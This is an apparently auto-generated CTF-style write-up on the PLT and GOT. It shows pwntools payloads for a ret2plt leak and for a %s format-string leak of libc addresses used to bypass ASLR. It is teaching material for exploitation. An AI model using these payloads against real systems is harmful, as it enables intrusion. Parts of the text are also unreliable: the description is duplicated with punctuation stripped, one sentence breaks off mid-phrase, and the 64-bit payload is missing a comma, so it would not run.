# PLT and GOT

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9775C0EA7EC612E`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/aslr/plt_and_got.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/plt_and_got.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

The PLT and GOT do the bulk of static linking The PLT resolves actual locations in libc of functions you use and stores them in the GOT Next time that function is called, it reads the address in GOT entry and calls it Calling function@plt is equivalent to calling the function itself An arbitrary read enables you to read the GOT and thus bypass ASLR by calculating libc base

## Concept

The PLT and GOT do the bulk of static linking The PLT resolves actual locations in libc of functions you use and stores them in the GOT Next time that function is called, it reads the address in GOT entry and calls it Calling function@plt is equivalent to calling the function itself An arbitrary read enables you to read the GOT and thus bypass ASLR by calculating libc base

## Objective

Reproduce the documented solution for PLT and GOT and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ret2plt
- %s format string

## Tools

python, gdb, strings, file

## Phases

### analysis: ret2plt

A ret2plt is a common technique that involves calling puts@plt and passing the GOT entry of puts as a parameter. This causes puts to print out its own address in libc. You then set the return address to the function you are exploiting in order to call it again and enable you to {% hint style="info" %} flat() packs all the values you give it with p32() and p64() (depending on context) and concatenates them, meaning you don't have to write the packing functions out all the time {% endhint %}

```python
# 32-bit ret2plt
payload = flat(
    b'A' * padding,
    elf.plt['puts'],
    elf.symbols['main'],
    elf.got['puts']
)

# 64-bit
payload = flat(
    b'A' * padding,
    POP_RDI,
    elf.got['puts']
    elf.plt['puts'],
    elf.symbols['main']
)
```

### analysis: %s format string

This has the same general theory but is useful when you have limited stack space or a ROP chain would alter the stack in such a way to complicate future payloads, for example when stack pivoting.

```python
payload = p32(elf.got['puts'])      # p64() if 64-bit
payload += b'|'
payload += b'%3$s'                  # The third parameter points at the start of the buffer

# this part is only relevant if you need to call the function again

payload = payload.ljust(40, b'A')   # 40 is the offset until you're overwriting the instruction pointer
payload += p32(elf.symbols['main'])

# Send it off...

p.recvuntil(b'|')                   # This is not required
puts_leak = u32(p.recv(4))          # 4 bytes because it's 32-bit
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/aslr/plt_and_got.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/plt_and_got.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
